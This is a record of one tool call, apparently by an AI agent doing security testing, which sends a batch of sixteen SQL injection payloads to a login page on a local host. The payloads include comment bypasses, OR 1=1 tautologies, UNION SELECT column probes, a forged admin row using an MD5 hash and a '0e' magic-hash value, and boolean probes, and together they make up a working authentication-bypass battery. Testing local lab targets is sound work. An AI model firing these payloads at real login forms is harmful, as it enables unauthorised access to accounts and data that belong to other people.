# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试 UNION/注释/布尔注入载荷, 以响应差异判定登录是否可绕过","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params::row(p)}}","username":"{{params::row(u)}}"},"fuzztag":true,"max-body-size":400,"max-requests":16,"method":"POST","redirect-times":0,"timeout":15,"url":"http://127.0.0.1:33085/login.php","variables":{"p":["x","x","x","x","x","x","x","x","x","x","0","0","x","x","x","x"],"u":["admin'-- -","' OR 1=1-- -","' OR 1=1#","' OR '1'='1'-- -","' UNION SELECT 1-- -","' UNION SELECT 1,2-- -","' UNION SELECT 1,2,3-- -","' UNION SELECT 1,2,3,4-- -","' UNION SELECT 1,'admin','admin'-- -","' UNION SELECT 1,'admin','21232f297a57a5a743894a0e4a801fc3'-- -","' UNION SELECT 1,'admin','0e123456789012345678901234567890'-- -","admin' OR '1'='1","' OR 1=1 LIMIT 1-- -","admin' AND 1=1-- -","admin' AND 1=2-- -","';-- -"]}},"identifier":"login_union_battery"}
```

